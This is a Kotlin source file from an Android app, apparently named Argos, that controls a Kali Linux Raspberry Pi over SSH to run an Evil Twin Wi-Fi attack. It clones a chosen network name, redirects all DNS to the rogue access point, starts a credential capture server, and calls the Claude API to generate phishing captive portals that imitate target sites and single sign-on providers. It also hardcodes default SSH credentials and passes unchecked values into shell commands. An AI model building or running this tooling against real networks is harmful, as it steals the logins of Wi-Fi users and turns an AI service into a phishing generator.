package com.example.argos.ssh

import android.content.Context
import android.content.Intent
import android.os.Environment
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import java.io.File

/**
 * Service pour exécuter des commandes SSH sur le Raspberry Pi
 * Utilise la même approche que SSHExecutor (Termux)
 */
class SSHService(private val context: Context) {
    
    // Configuration SSH
    private val sshHost = "192.168.50.1" // IP du Raspberry Pi hotspot management (wlan0)
    private val sshHostDev = "192.168.137.10" // IP du Raspberry Pi en mode dev (Ethernet)
    private val sshUser = "kali"
    private val sshPass = "kali" // Mot de passe SSH (à sécuriser plus tard)
    
    private val sharedDir = File(
        Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
        "Argos/ssh"
    )
    
    init {
        if (!sharedDir.exists()) {
            sharedDir.mkdirs()
        }
    }
    
    /**
     * Exécute une commande SSH via Termux (même approche que SSHExecutor)
     */
    suspend fun executeCommand(command: String, useDev: Boolean = false, onLog: ((String) -> Unit)? = null): Result<String> = withContext(Dispatchers.IO) {
        try {
            val host = if (useDev) sshHostDev else sshHost
            
            android.util.Log.d("SSHService", "SSH -> $host")
            android.util.Log.d("SSHService", "CMD: $command")
            onLog?.invoke("Connexion à $host...")
            
            // Échapper les guillemets simples pour que la commande tienne dans '...'
            // On remplace ' par '\'' pour fermer la quote, insérer un quote échappé, et rouvrir la quote
            val escapedCommand = command.replace("'", "'\\''")
            
            // Créer un script SSH
            // Utilisation de sshpass pour passer le mot de passe automatiquement
            val termuxPath = "/data/data/com.termux/files/usr/bin"
            val sshScript = """
                #!${termuxPath}/bash
                cd ${sharedDir.absolutePath}
                
                export PATH=${"$"}PATH:${termuxPath}
                
                # Vérifier si sshpass est installé
                if ! command -v sshpass &> /dev/null; then
                    echo "ERREUR: sshpass n'est pas installé. Veuillez lancer 'pkg install sshpass' dans Termux." > ssh_output.txt
                    echo "DONE" >> ssh_output.txt
                    exit 1
                fi
                
                # Exécuter la commande SSH avec sshpass
                sshpass -p '$sshPass' ssh -o StrictHostKeyChecking=no -o BatchMode=no -o ConnectTimeout=10 $sshUser@$host '$escapedCommand' > ssh_output.txt 2>&1
                
                echo "DONE" >> ssh_output.txt
            """.trimIndent()
            
            val scriptFile = File(sharedDir, "ssh_exec.sh")
            scriptFile.writeText(sshScript)
            scriptFile.setExecutable(true)
            
            // Nettoyer l'ancien output
            val outputFile = File(sharedDir, "ssh_output.txt")
            if (outputFile.exists()) {
                outputFile.delete()
            }
            
            // Lancer via Termux
            launchTermux(scriptFile.absolutePath)
            onLog?.invoke("Commande envoyée à Termux...")
            
            // Attendre le résultat (timeout augmenté à 180s pour l'IA)
            var attempts = 0
            val maxAttempts = 180
            var lastContentLength = 0
            
            while (attempts < maxAttempts) {
                delay(1000)
                attempts++
                
                if (outputFile.exists()) {
                    val content = outputFile.readText()
                    
                    // Détecter les nouveaux logs
                    if (content.length > lastContentLength) {
                        val newContent = content.substring(lastContentLength)
                        if (onLog != null) {
                            newContent.lines().forEach { line ->
                                if (line.isNotBlank() && !line.contains("DONE")) {
                                    onLog(line)
                                }
                            }
                        }
                        lastContentLength = content.length
                    }
                    
                    // Log uniquement tous les 10s
                    if (attempts % 10 == 0) {
                        android.util.Log.d("SSHService", "${attempts}s...")
                    }
                    
                    if (content.contains("DONE")) {
                        val result = content.replace("DONE", "").trim()
                        android.util.Log.d("SSHService", "✓ Résultat: $result")
                        return@withContext Result.success(result)
                    }
                }
            }
            
            android.util.Log.e("SSHService", "Timeout ${maxAttempts}s")
            onLog?.invoke("❌ Timeout après ${maxAttempts}s")
            
            // Si timeout, on essaie de lire ce qu'il y a quand même
            if (outputFile.exists()) {
                val content = outputFile.readText()
                return@withContext Result.failure(Exception("Timeout. Logs: $content"))
            }
            
            Result.failure(Exception("Timeout après ${maxAttempts}s"))
            
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur: ${e.message}")
            onLog?.invoke("❌ Erreur: ${e.message}")
            Result.failure(e)
        }
    }
    
    /**
     * Lance Termux avec un script
     */
    private fun launchTermux(scriptPath: String) {
        try {
            val intent = Intent()
            intent.action = "com.termux.RUN_COMMAND"
            intent.setClassName("com.termux", "com.termux.app.RunCommandService")
            intent.putExtra("com.termux.RUN_COMMAND_PATH", "/data/data/com.termux/files/usr/bin/bash")
            intent.putExtra("com.termux.RUN_COMMAND_ARGUMENTS", arrayOf(scriptPath))
            intent.putExtra("com.termux.RUN_COMMAND_BACKGROUND", true)
            
            context.startService(intent)
            
            android.util.Log.d("SSHService", "✓ Termux lancé")
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur Termux", e)
            throw e
        }
    }
    
    /**
     * Upload un fichier vers le Raspberry Pi
     */
    suspend fun uploadFile(fileName: String, content: String): Result<String> = withContext(Dispatchers.IO) {
        try {
            // Le chemin où on va stocker le fichier HTML sur le Pi (dossier custom)
            val remotePath = "/home/kali/argos/api/templates/custom/$fileName"
            
            android.util.Log.d("SSHService", "Upload du template HTML vers $remotePath")
            
            // Créer le dossier si nécessaire
            val mkdirCommand = "mkdir -p /home/kali/argos/api/templates/custom"
            executeCommand(mkdirCommand, useDev = false)
            
            // Encodage Base64 pour éviter les problèmes de caractères spéciaux dans le HTML
            val base64Content = android.util.Base64.encodeToString(content.toByteArray(), android.util.Base64.NO_WRAP)
            
            // Commande : echo "BASE64" | base64 -d > destination
            val command = "echo '$base64Content' | base64 -d > $remotePath"
            
            // Utiliser la connexion WiFi management (192.168.50.1)
            val result = executeCommand(command, useDev = false)
            
            if (result.isSuccess) {
                android.util.Log.d("SSHService", "Template HTML uploadé avec succès")
                Result.success(remotePath)
            } else {
                Result.failure(result.exceptionOrNull() ?: Exception("Erreur upload"))
            }
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur upload", e)
            Result.failure(e)
        }
    }

    /**
     * Génère une page captive via le script Python sur le Raspberry Pi
     */
    suspend fun generateCaptivePage(
        targetUrl: String,
        ssoProviders: List<String>,
        onLog: ((String) -> Unit)? = null
    ): Result<String> = withContext(Dispatchers.IO) {
        try {
            // Clé API Claude (fournie par l'utilisateur)
            val apiKey = BuildConfig.ANTHROPIC_API_KEY
            
            // Construire la commande - IMPORTANT: toujours passer un paramètre SSO (vide si aucun)
            val ssoParam = if (ssoProviders.isEmpty()) "none" else ssoProviders.joinToString(",").lowercase()
            
            // On exporte la clé API avant de lancer le script
            // Configuration du proxy pour utiliser la connexion du téléphone (si disponible via reverse SSH ou autre)
            // Pour l'instant, on suppose que le Pi a accès à Internet via le partage de connexion USB/Ethernet
            // Si le Pi n'a pas Internet, on peut utiliser un proxy SOCKS via SSH (ssh -D) mais cela demande une config complexe côté Android
            
            // Solution alternative : Utiliser curl avec un proxy si nécessaire, mais ici le script Python utilise requests
            // On va ajouter une vérification de la connexion Internet avant de lancer le script
            
            val checkConnectionCmd = "ping -c 1 8.8.8.8 > /dev/null 2>&1 || echo 'NO_INTERNET'"
            
            val command = """
                if ping -c 1 8.8.8.8 > /dev/null 2>&1; then
                    export ANTHROPIC_API_KEY=$apiKey
                    cd /home/kali/argos/api
                    source venv/bin/activate
                    python3 generate_captive.py $targetUrl $ssoParam
                else
                    echo "ERREUR: Pas de connexion Internet sur le Raspberry Pi. Impossible de contacter l'API Claude."
                    echo "Veuillez vérifier que le Pi est connecté à Internet (via Ethernet partagé ou WiFi)."
                fi
            """.trimIndent()
            
            android.util.Log.d("SSHService", "▶ Génération: $targetUrl [$ssoParam]")
            onLog?.invoke("Préparation de la commande pour $targetUrl...")
            
            // Essayer d'abord avec l'IP Evil Twin
            var result = executeCommand(command, useDev = false, onLog = onLog)
            
            // Si échec, essayer avec l'IP dev
            if (result.isFailure) {
                android.util.Log.w("SSHService", "Retry avec IP dev")
                onLog?.invoke("⚠️ Échec sur 192.168.50.1, tentative sur 192.168.137.10...")
                result = executeCommand(command, useDev = true, onLog = onLog)
            }
            
            if (result.isSuccess) {
                val output = result.getOrNull() ?: ""
                
                // Extraire le chemin du fichier généré - plusieurs formats possibles
                val filePathRegex1 = Regex("📄 Fichier\\s*:\\s*(.+\\.html)")
                val filePathRegex2 = Regex("Fichier sauvegardé\\s*:\\s*(.+\\.html)")
                val filePathRegex3 = Regex("(/home/kali/argos/api/templates/custom/.+\\.html)")
                
                val match = filePathRegex1.find(output) 
                    ?: filePathRegex2.find(output) 
                    ?: filePathRegex3.find(output)
                
                if (match != null) {
                    val filePath = match.groupValues[1].trim()
                    android.util.Log.d("SSHService", "✓ Fichier: $filePath")
                    Result.success(filePath)
                } else {
                    android.util.Log.e("SSHService", "❌ Chemin non trouvé dans: $output")
                    Result.failure(Exception("Chemin du fichier non trouvé dans la sortie"))
                }
            } else {
                result
            }
            
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur génération", e)
            Result.failure(e)
        }
    }
    
    /**
     * Récupère le contenu HTML d'un fichier depuis le Raspberry Pi
     */
    suspend fun getHtmlContent(filePath: String): Result<String> = withContext(Dispatchers.IO) {
        try {
            val command = "cat $filePath"
            val result = executeCommand(command)
            
            if (result.isSuccess) {
                val html = result.getOrNull() ?: ""
                android.util.Log.d("SSHService", "✓ HTML: ${html.length} chars")
            }
            
            result
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur HTML", e)
            Result.failure(e)
        }
    }
    
    /**
     * Démarre le serveur de capture sur le Raspberry Pi
     */
    suspend fun startCaptureServer(): Result<String> = withContext(Dispatchers.IO) {
        try {
            val command = "cd /home/kali/argos/api && source venv/bin/activate && nohup python3 capture_server.py > /home/kali/argos/logs/capture.log 2>&1 &"
            executeCommand(command)
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur start server", e)
            Result.failure(e)
        }
    }
    
    /**
     * Arrête le serveur de capture
     */
    suspend fun stopCaptureServer(): Result<String> = withContext(Dispatchers.IO) {
        try {
            val command = "pkill -f capture_server.py"
            executeCommand(command)
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur stop server", e)
            Result.failure(e)
        }
    }

    /**
     * Démarre l'attaque Evil Twin sur l'interface secondaire (wlan1)
     * ATTENTION: La configuration actuelle du Pi utilise wlan1 pour le management
     * Il faut d'abord reconfigurer le Pi pour inverser les rôles des interfaces
     */
    suspend fun startEvilTwin(ssid: String, channel: Int, templatePath: String): Result<String> = withContext(Dispatchers.IO) {
        try {
            // Utiliser directement wlan1 pour l'Evil Twin sans toucher à wlan0
            // wlan0 reste pour le management (192.168.50.1)
            // wlan1 sera utilisé pour l'Evil Twin (192.168.100.1)
            
            android.util.Log.d("SSHService", "Création Evil Twin: $ssid sur canal $channel")
            val hostapdConf = """
                interface=wlan1
                driver=nl80211
                ssid=$ssid
                hw_mode=g
                channel=$channel
                macaddr_acl=0
                auth_algs=1
                ignore_broadcast_ssid=0
            """.trimIndent()
            
            // L'Evil Twin utilise une plage IP différente (192.168.100.x)
            val evilTwinIp = "192.168.100.1"
            val dnsmasqConf = """
                interface=wlan1
                bind-interfaces
                listen-address=$evilTwinIp
                dhcp-range=192.168.100.10,192.168.100.250,12h
                dhcp-option=3,$evilTwinIp
                dhcp-option=6,$evilTwinIp
                address=/#/$evilTwinIp
            """.trimIndent()
            
            // Utiliser le script déjà installé sur le Pi
            val command = if (templatePath.isNotEmpty()) {
                "/home/kali/argos/start_evil_twin_final.sh '$ssid' $channel '$templatePath'"
            } else {
                "/home/kali/argos/start_evil_twin_final.sh '$ssid' $channel"
            }
            
            android.util.Log.d("SSHService", "Exécution: $command")
            
            // Exécuter le script via SSH
            val result = executeCommand(command, useDev = false)
            
            if (result.isSuccess) {
                android.util.Log.d("SSHService", "✅ Evil Twin démarré avec succès")
                Result.success("Evil Twin démarré: $ssid")
            } else {
                android.util.Log.e("SSHService", "❌ Échec: ${result.exceptionOrNull()?.message}")
                Result.failure(result.exceptionOrNull() ?: Exception("Erreur démarrage Evil Twin"))
            }
            
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur startEvilTwin", e)
            Result.failure(e)
        }
    }

    /**
     * Arrête l'attaque Evil Twin
     */
    suspend fun stopEvilTwin(): Result<String> = withContext(Dispatchers.IO) {
        try {
            // Utiliser le script d'arrêt installé sur le Pi
            val command = "/home/kali/argos/stop_evil_twin.sh"
            
            android.util.Log.d("SSHService", "Arrêt Evil Twin...")
            
            val result = executeCommand(command, useDev = false)
            
            if (result.isSuccess) {
                android.util.Log.d("SSHService", "✅ Evil Twin arrêté")
                Result.success("Evil Twin arrêté")
            } else {
                android.util.Log.e("SSHService", "❌ Erreur arrêt: ${result.exceptionOrNull()?.message}")
                Result.failure(result.exceptionOrNull() ?: Exception("Erreur arrêt Evil Twin"))
            }
            
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur stopEvilTwin", e)
            Result.failure(e)
        }
    }
    
    /**
     * Reset complet du réseau management - remet tout à zéro
     */
    suspend fun resetManagementNetwork(): Result<String> = withContext(Dispatchers.IO) {
        try {
            android.util.Log.d("SSHService", "🔄 Reset complet du réseau...")
            
            val command = "/home/kali/argos/reset_network.sh"
            val result = executeCommand(command, useDev = true) // Utiliser Ethernet pendant le reset
            
            if (result.isSuccess) {
                android.util.Log.d("SSHService", "✅ Réseau réinitialisé")
                Result.success("Réseau management réinitialisé")
            } else {
                android.util.Log.e("SSHService", "❌ Erreur reset: ${result.exceptionOrNull()?.message}")
                Result.failure(result.exceptionOrNull() ?: Exception("Erreur reset réseau"))
            }
            
        } catch (e: Exception) {
            android.util.Log.e("SSHService", "Erreur resetManagementNetwork", e)
            Result.failure(e)
        }
    }
}

